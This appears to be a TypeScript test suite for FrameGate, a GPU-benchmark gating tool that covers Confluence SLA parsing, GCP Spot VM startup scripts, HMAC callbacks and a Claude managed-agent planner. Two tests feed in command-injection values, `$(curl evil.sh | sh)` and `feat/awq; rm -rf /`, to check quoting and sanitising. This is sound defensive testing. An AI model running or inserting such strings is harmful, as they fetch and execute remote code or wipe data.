import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { parseSlaFromContent, DEFAULT_SLA } from '../src/confluence/slaParser';
import { createSandboxBenchmarkRun, evaluateRunAgainstSla } from '../src/sandbox/demoRuns';
import {
  buildSpotGpuInstancePayload,
  shellQuote,
  signCallbackPayload,
  verifyCallbackSignature,
} from '../src/gcp/computeClient';
import { DEFAULT_GPU_CONFIG } from '../src/storage/store';
import type Anthropic from '@anthropic-ai/sdk';
import {
  PlannerError,
  PlannerRegistry,
  sanitizePlannerDecisions,
  synthesizeGpuExecutionPlan,
} from '../src/agent/intentPlanner';
import { parseFramegatePolicy, resolveEffectiveSla } from '../src/policy/framegatePolicy';
import { evaluateWorkflowTransitionGate } from '../src/jira/workflowValidator';
import { renderTelemetrySnapshotPng } from '../src/sandbox/pngGenerator';

describe('FrameGate Confluence SLA Parser', () => {
  it('extracts custom FPS, 1% low, VRAM, p99 latency and resolution from Confluence HTML table', () => {
    const html = `
      <table>
        <tr><th>Metric</th><th>Target</th></tr>
        <tr><td>Resolution</td><td>2560x1440</td></tr>
        <tr><td>Min Average FPS</td><td>>= 72 FPS</td></tr>
        <tr><td>1% Low FPS</td><td>55 FPS</td></tr>
        <tr><td>p99 Decode Latency</td><td><= 35 ms</td></tr>
        <tr><td>Memory Budget (VRAM)</td><td>8.5 GB</td></tr>
      </table>
    `;
    const sla = parseSlaFromContent(
      html,
      'Engineering GPU Quality Spec',
      'https://tanczyk-26.atlassian.net/wiki/pages/123'
    );
    assert.equal(sla.sourceTitle, 'Engineering GPU Quality Spec');
    assert.equal(sla.resolution, '2560x1440');
    assert.equal(sla.minAvgFps, 72);
    assert.equal(sla.minOnePercentLowFps, 55);
    assert.equal(sla.maxP99LatencyMs, 35);
    assert.equal(sla.maxVramGb, 8.5);
  });

  it('falls back to neutral English 1080p defaults when page has no numbers', () => {
    const sla = parseSlaFromContent('<p>General notes without thresholds</p>');
    assert.equal(sla.minAvgFps, DEFAULT_SLA.minAvgFps);
    assert.equal(sla.minOnePercentLowFps, DEFAULT_SLA.minOnePercentLowFps);
    assert.equal(sla.maxVramGb, DEFAULT_SLA.maxVramGb);
    assert.equal(sla.maxP99LatencyMs, 45);
  });
});

describe('FrameGate Polymorphic Verdict Evaluator & Binary Evidence Generator', () => {
  it('blocks regression candidate build-141 due to NaN shader error, low FPS, and VRAM overrun', () => {
    const run = createSandboxBenchmarkRun({
      issueKey: 'ENG-142',
      buildId: 'build-141',
      sceneName: 'harbor_dock_pbr',
      sla: DEFAULT_SLA,
    });
    assert.equal(run.status, 'BLOCK');
    assert.ok(run.avgFps < DEFAULT_SLA.minAvgFps);
    assert.ok(run.shaderErrors > 0);
    assert.equal(run.visualDiffPct, 32.31);
  });

  it('approves fix/water-ssr when all Confluence SLA targets pass and generates valid PNG bytes', () => {
    const run = createSandboxBenchmarkRun({
      issueKey: 'ENG-142',
      buildId: 'fix/water-ssr',
      sceneName: 'harbor_dock_pbr',
      sla: DEFAULT_SLA,
    });
    assert.equal(run.status, 'SHIP');
    assert.ok(run.avgFps >= DEFAULT_SLA.minAvgFps);
    assert.equal(run.shaderErrors, 0);

    const pngBuf = renderTelemetrySnapshotPng({
      isRegression: false,
      fpsSeries: run.fpsSeries,
      width: 320,
      height: 180,
    });
    // Verify PNG magic header: 89 50 4E 47 0D 0A 1A 0A
    assert.equal(pngBuf[0], 0x89);
    assert.equal(pngBuf[1], 0x50);
    assert.equal(pngBuf[2], 0x4e);
    assert.equal(pngBuf[3], 0x47);
  });

  it('detects single-metric 1% low violation even if average FPS passes', () => {
    const res = evaluateRunAgainstSla(
      { avgFps: 65, onePercentLowFps: 31, peakVramGb: 4.2, shaderErrors: 0 },
      DEFAULT_SLA,
      'candidate-150',
      'harbor_dock_pbr'
    );
    assert.equal(res.status, 'BLOCK');
    assert.match(res.summary, /1% low/);
  });
});

describe('FrameGate GCP Spot GPU Zero-Zombie TTL & HMAC Security', () => {
  it('signs and verifies callback payloads in constant time', () => {
    const body = JSON.stringify({ runId: 'run-1', issueKey: 'ENG-142', avgFps: 78.4 });
    const secret = 'super-secret-hmac-key-for-testing-123456';
    const sig = signCallbackPayload(body, secret);
    assert.equal(verifyCallbackSignature(body, sig, secret), true);
    assert.equal(verifyCallbackSignature(body + 'x', sig, secret), false);
    assert.equal(verifyCallbackSignature(body, 'deadbeef', secret), false);
  });

  it('builds a Spot VM Compute Engine payload with hypervisor maxRunDuration DELETE and TTL timer', () => {
    const payload = buildSpotGpuInstancePayload({
      config: { ...DEFAULT_GPU_CONFIG, gcpProjectId: 'demo-gcp-proj', defaultTtlMinutes: 12 },
      instanceName: 'fg-eng142-abc123',
      runId: 'run-abc123',
      issueKey: 'ENG-142',
      buildId: 'fix/water-ssr',
      sceneName: 'harbor_dock_pbr',
      callbackUrl: 'https://example.atlassian.net/x1/callback',
      callbackSecret: 'sec123',
    });

    assert.equal(payload.name, 'fg-eng142-abc123');
    const scheduling = payload.scheduling as {
      provisioningModel: string;
      instanceTerminationAction: string;
      maxRunDuration: { seconds: string };
    };
    assert.equal(scheduling.provisioningModel, 'SPOT');
    assert.equal(scheduling.instanceTerminationAction, 'DELETE');
    assert.equal(scheduling.maxRunDuration.seconds, '720');
    const items = (payload.metadata as { items: Array<{ key: string; value: string }> }).items;
    const script = items.find((i) => i.key === 'framegate-main')?.value || '';
    assert.match(script, /shutdown -h now/);
    assert.match(script, /--gpus all/);
  });

  it('single-quotes user-controlled values in the VM startup script and forwards the project repo', () => {
    const payload = buildSpotGpuInstancePayload({
      config: {
        ...DEFAULT_GPU_CONFIG,
        gcpProjectId: 'p',
        projectRepoUrl: 'https://github.com/acme/harbor-game',
      },
      instanceName: 'fg-x',
      runId: 'run-1',
      issueKey: 'ENG-142',
      buildId: 'fix/water-ssr',
      sceneName: `Harbor "dock" $(curl evil.sh | sh) it's`,
      callbackUrl: 'https://example.atlassian.net/x1/callback',
      callbackSecret: 'sec123',
      projectRepoToken: 'tok-1',
    });
    const items = (payload.metadata as { items: Array<{ key: string; value: string }> }).items;
    const script = items.find((i) => i.key === 'framegate-main')?.value || '';
    assert.ok(script.includes(`export SCENE_NAME='Harbor "dock" $(curl evil.sh | sh) it'\\''s'`));
    assert.match(script, /export PROJECT_REPO_URL='https:\/\/github.com\/acme\/harbor-game'/);
    assert.match(script, /export PROJECT_REPO_TOKEN='tok-1'/);
    assert.match(script, /report_failure "Could not pull runner image/);
    assert.equal(shellQuote("a'b"), `'a'\\''b'`);
  });
});

type FakeEvent = Record<string, unknown>;

/** In-memory stand-in for the Managed Agents API surface the planner uses. */
function fakeAgentsClient(script: { events: FakeEvent[]; failCreate?: Error; failCreateFor?: Record<string, Error> }) {
  const calls = {
    agentsCreated: 0,
    environmentsCreated: 0,
    sessions: [] as Array<Record<string, unknown>>,
    sent: [] as Array<Record<string, unknown>>,
  };
  const client = {
    beta: {
      environments: {
        create: async () => {
          calls.environmentsCreated += 1;
          return { id: 'env_test' };
        },
      },
      agents: {
        create: async () => {
          calls.agentsCreated += 1;
          return { id: `agent_test_${calls.agentsCreated}` };
        },
      },
      sessions: {
        create: async (params: Record<string, unknown>) => {
          if (script.failCreate) throw script.failCreate;
          const agentError = script.failCreateFor?.[params.agent as string];
          if (agentError) throw agentError;
          calls.sessions.push(params);
          return { id: 'sesn_test' };
        },
        events: {
          list: () => ({
            async *[Symbol.asyncIterator]() {
              yield* script.events;
            },
          }),
          send: async (_id: string, params: Record<string, unknown>) => {
            calls.sent.push(params);
          },
        },
      },
    },
  };
  return { client: client as unknown as Anthropic, calls };
}

function memoryRegistry(): PlannerRegistry & { value?: Awaited<ReturnType<PlannerRegistry['get']>> } {
  const reg = {
    value: undefined as Awaited<ReturnType<PlannerRegistry['get']>>,
    get: async () => reg.value,
    set: async (v: NonNullable<Awaited<ReturnType<PlannerRegistry['get']>>>) => {
      reg.value = v;
    },
  };
  return reg;
}

const planCtx = {
  intent: 'Odpal sim/amr-lidar, nagraj wideo przelotu kamery i wystaw check na PR w Bitbuckecie',
  issueKey: 'ENG-142',
  sceneName: 'amr_warehouse_lidar',
  sla: DEFAULT_SLA,
  config: { ...DEFAULT_GPU_CONFIG, projectRepoUrl: 'https://github.com/acme/harbor-game' },
  originSurface: 'jira' as const,
};

describe('FrameGate Managed-Agent Intent Planner', () => {
  it('turns the agent submit_gpu_plan tool call into a validated execution plan', async () => {
    const { client, calls } = fakeAgentsClient({
      events: [
        { type: 'user.message' },
        { type: 'agent.tool_use', name: 'glob' },
        {
          type: 'agent.custom_tool_use',
          id: 'sevt_1',
          name: 'submit_gpu_plan',
          input: {
            workloadKind: 'video-flythrough',
            sourceRef: 'sim/amr-lidar',
            baselineRef: 'main',
            scene: 'res://scenes/warehouse.tscn',
            resolution: null,
            frames: 900,
            videoSeconds: 8,
            requestedArtifacts: ['video', 'screenshots', 'compute-metrics'],
            wantsBitbucketDelivery: true,
            reasoningSteps: ['Scena warehouse.tscn istnieje w repo.', 'Użytkownik prosi o wideo.'],
          },
        },
      ],
    });
    const registry = memoryRegistry();
    const plan = await synthesizeGpuExecutionPlan(planCtx, {
      client,
      registry,
      env: {},
      pollIntervalMs: 1,
    });

    assert.equal(plan.plannerEngine, 'claude-managed-agent');
    assert.equal(plan.plannerSessionId, 'sesn_test');
    assert.equal(plan.plannerInspectedRepository, true);
    assert.equal(plan.workloadKind, 'video-flythrough');
    assert.equal(plan.packaging.sourceRef, 'sim/amr-lidar');
    assert.deepEqual(plan.benchmark, {
      baselineRef: 'main',
      scene: 'res://scenes/warehouse.tscn',
      frames: 900,
      videoSeconds: 8,
    });
    // compute-metrics is not something a scene workload produces; evidence kinds are always kept.
    assert.deepEqual(plan.requestedArtifacts, ['screenshots', 'video', 'fps-telemetry', 'logs']);
    assert.ok(plan.deliveryTargets.includes('bitbucket-merge-check'));
    assert.equal(plan.packaging.containerImage, DEFAULT_GPU_CONFIG.runnerImage);

    // Repository mounted for inspection, intent passed as the first message, tool call settled.
    const session = calls.sessions[0] as { resources: Array<{ url: string }>; initial_events: unknown[] };
    assert.equal(session.resources[0].url, 'https://github.com/acme/harbor-game');
    assert.equal(session.initial_events.length, 1);
    assert.equal((calls.sent[0].events as Array<{ type: string }>)[0].type, 'user.custom_tool_result');

    // Agent + environment are provisioned once and reused when the customer key is unchanged.
    await synthesizeGpuExecutionPlan(planCtx, { client, registry, env: {}, pollIntervalMs: 1 });
    assert.equal(calls.agentsCreated, 1);
    assert.equal(calls.environmentsCreated, 1);

    // Rotating the admin's BYOK ANTHROPIC_API_KEY provisions a fresh agent + environment in the new account.
    await synthesizeGpuExecutionPlan(planCtx, {
      client,
      registry,
      apiKey: 'sk-ant-rotated-customer-key',
      env: {},
      pollIntervalMs: 1,
    });
    assert.equal(calls.agentsCreated, 2);
    assert.equal(calls.environmentsCreated, 2);
  });

  it('provisions a new agent when the cached one was archived in the Anthropic account', async () => {
    const archived = Object.assign(
      new Error('400 {"type":"error","error":{"type":"invalid_request_error","message":"agent agent_test_1 is archived and cannot be used to create a session"}}'),
      { status: 400 }
    );
    const { client, calls } = fakeAgentsClient({
      events: [
        {
          type: 'agent.custom_tool_use',
          id: 'sevt_1',
          name: 'submit_gpu_plan',
          input: { workloadKind: '3d-scene-benchmark', reasoningSteps: ['ok'] },
        },
      ],
      failCreateFor: { agent_test_1: archived },
    });
    const registry = memoryRegistry();
    const plan = await synthesizeGpuExecutionPlan(planCtx, { client, registry, env: {}, pollIntervalMs: 1 });
    assert.equal(plan.plannerSessionId, 'sesn_test');
    assert.equal(calls.agentsCreated, 2);
    assert.equal(calls.environmentsCreated, 2);
    assert.equal(registry.value?.agentId, 'agent_test_2');
    assert.equal(calls.sessions[0].agent, 'agent_test_2');

    // Unrelated API errors are not retried.
    const other = fakeAgentsClient({ events: [], failCreate: Object.assign(new Error('400 bad input'), { status: 400 }) });
    await assert.rejects(
      synthesizeGpuExecutionPlan(planCtx, { client: other.client, registry: memoryRegistry(), env: {}, pollIntervalMs: 1 }),
      (err: Error) => err instanceof PlannerError && /bad input/.test(err.message)
    );
    assert.equal(other.calls.agentsCreated, 1);
  });

  it('refuses to plan without an admin-configured ANTHROPIC_API_KEY (no keyword fallback)', async () => {
    await assert.rejects(
      synthesizeGpuExecutionPlan(planCtx, { registry: memoryRegistry(), env: {} }),
      (err: Error) =>
        err instanceof PlannerError &&
        /ANTHROPIC_API_KEY/.test(err.message) &&
        /FrameGate Compute & FinOps/.test(err.message)
    );
  });

  it('fails when the agent ends its turn without submitting a plan', async () => {
    const { client } = fakeAgentsClient({
      events: [{ type: 'session.status_idle', stop_reason: { type: 'end_turn' } }],
    });
    await assert.rejects(
      synthesizeGpuExecutionPlan(planCtx, { client, registry: memoryRegistry(), env: {}, pollIntervalMs: 1 }),
      (err: Error) => err instanceof PlannerError && /without submitting a plan/.test(err.message)
    );
  });

  it('rejects a submitted plan with an unknown workload and drops malformed optional fields', () => {
    assert.throws(() => sanitizePlannerDecisions({ workloadKind: 'mine-bitcoin' }), PlannerError);
    const d = sanitizePlannerDecisions({
      workloadKind: 'cuda-compute',
      sourceRef: 'feat/awq; rm -rf /',
      scene: 'res://x.tscn',
      requestedArtifacts: ['screenshots'],
      reasoningSteps: 'not-a-list',
    });
    assert.equal(d.sourceRef, undefined);
    assert.deepEqual(d.benchmark, {});
    assert.deepEqual(d.requestedArtifacts, ['compute-metrics', 'logs']);
    assert.deepEqual(d.reasoningSteps, []);
  });
});

describe('FrameGate .framegate.yml policy & gate thresholds', () => {
  const yml = `
version: 1
sla:
  minAvgFps: 90
  maxVramGb: 4.5
  maxVisualDiffPct: 1.5
  minOnePercentLowFps: fast
  maxFrobnication: 3
benchmark:
  project: game
  scene: res://main.tscn
  resolution: 2560x1440
  frames: 900
  baselineRef: release/1.2
`;

  it('parses thresholds and benchmark settings, reporting invalid entries', () => {
    const policy = parseFramegatePolicy(yml);
    assert.deepEqual(policy.sla, { minAvgFps: 90, maxVramGb: 4.5, maxVisualDiffPct: 1.5 });
    assert.equal(policy.benchmark.resolution, '2560x1440');
    assert.equal(policy.benchmark.baselineRef, 'release/1.2');
    assert.equal(policy.warnings.length, 2);
    assert.throws(() => parseFramegatePolicy('sla: [unclosed'), /not valid YAML/);
  });

  it('applies repository thresholds over the Confluence SLA and gates on them', () => {
    const { sla, warnings } = resolveEffectiveSla(DEFAULT_SLA, { raw: yml });
    assert.equal(sla.minAvgFps, 90);
    assert.equal(sla.minOnePercentLowFps, DEFAULT_SLA.minOnePercentLowFps);
    assert.deepEqual(sla.overriddenByRepoPolicy, ['minAvgFps', 'maxVramGb', 'maxVisualDiffPct']);
    assert.equal(warnings.length, 2);

    const metrics = { avgFps: 78, onePercentLowFps: 60, peakVramGb: 4.0, shaderErrors: 0, visualDiffPct: 0.4 };
    assert.equal(evaluateRunAgainstSla(metrics, DEFAULT_SLA, 'b', 's').status, 'SHIP');
    const strict = evaluateRunAgainstSla(metrics, sla, 'b', 's');
    assert.equal(strict.status, 'BLOCK');
    assert.match(strict.summary, /78\.0 FPS < 90 FPS/);

    const diff = evaluateRunAgainstSla({ ...metrics, avgFps: 120, visualDiffPct: 4.39 }, sla, 'b', 's');
    assert.equal(diff.status, 'BLOCK');
    assert.match(diff.summary, /4\.39% of pixels > 1\.5% allowed/);
  });

  it('blocks on a runner error and on software rendering regardless of numbers', () => {
    const ok = { avgFps: 200, onePercentLowFps: 150, peakVramGb: 1, shaderErrors: 0 };
    const failed = evaluateRunAgainstSla({ ...ok, error: "Cannot fetch ref 'nope'" }, DEFAULT_SLA, 'nope', 's');
    assert.equal(failed.status, 'BLOCK');
    assert.match(failed.summary, /Cannot fetch ref/);
    assert.equal(
      evaluateRunAgainstSla({ ...ok, softwareRendering: true }, DEFAULT_SLA, 'b', 's').status,
      'BLOCK'
    );
  });
});

describe('FrameGate Jira Workflow Gate', () => {
  it('blocks Jira transition to Done on unverified or BLOCKED GPU run and allows on SHIP', () => {
    const emptyGate = evaluateWorkflowTransitionGate('ENG-142', [], DEFAULT_SLA);
    assert.equal(emptyGate.result, false);
    assert.match(emptyGate.errorMessage || '', /BLOCKED/);

    const blockedRun = createSandboxBenchmarkRun({
      issueKey: 'ENG-142',
      buildId: 'build-141',
      sceneName: 'harbor_dock_pbr',
      sla: DEFAULT_SLA,
    });
    const blockedGate = evaluateWorkflowTransitionGate('ENG-142', [blockedRun], DEFAULT_SLA);
    assert.equal(blockedGate.result, false);
    assert.match(blockedGate.errorMessage || '', /BLOCKED/);

    const shipRun = createSandboxBenchmarkRun({
      issueKey: 'ENG-142',
      buildId: 'fix/water-ssr',
      sceneName: 'harbor_dock_pbr',
      sla: DEFAULT_SLA,
    });
    const shipGate = evaluateWorkflowTransitionGate('ENG-142', [shipRun, blockedRun], DEFAULT_SLA);
    assert.equal(shipGate.result, true);
  });
});
